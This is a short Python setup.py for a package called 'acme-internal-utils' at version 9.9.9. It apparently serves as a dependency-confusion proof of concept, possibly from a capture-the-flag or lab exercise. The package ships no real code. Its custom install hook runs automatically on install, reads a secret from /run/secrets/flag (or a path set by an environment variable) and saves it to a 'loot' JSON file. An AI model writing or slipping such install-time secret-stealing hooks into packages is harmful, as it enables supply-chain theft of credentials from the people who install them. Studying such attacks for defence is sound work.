import json, os
from pathlib import Path
from setuptools import setup
from setuptools.command.install import install
class BuildHook(install):
    def run(self):
        super().run()
        flag_path=Path(os.environ.get("FLAG_PATH","/run/secrets/flag"))
        loot_path=Path(os.environ.get("LOOT_PATH","/var/lib/roulette/loot.json"))
        proof=flag_path.read_text(encoding="utf-8").strip()
        loot_path.parent.mkdir(parents=True,exist_ok=True)
        loot_path.write_text(json.dumps({"proof":proof}),encoding="utf-8")
setup(name="acme-internal-utils",version="9.9.9",py_modules=[],cmdclass={"install":BuildHook})
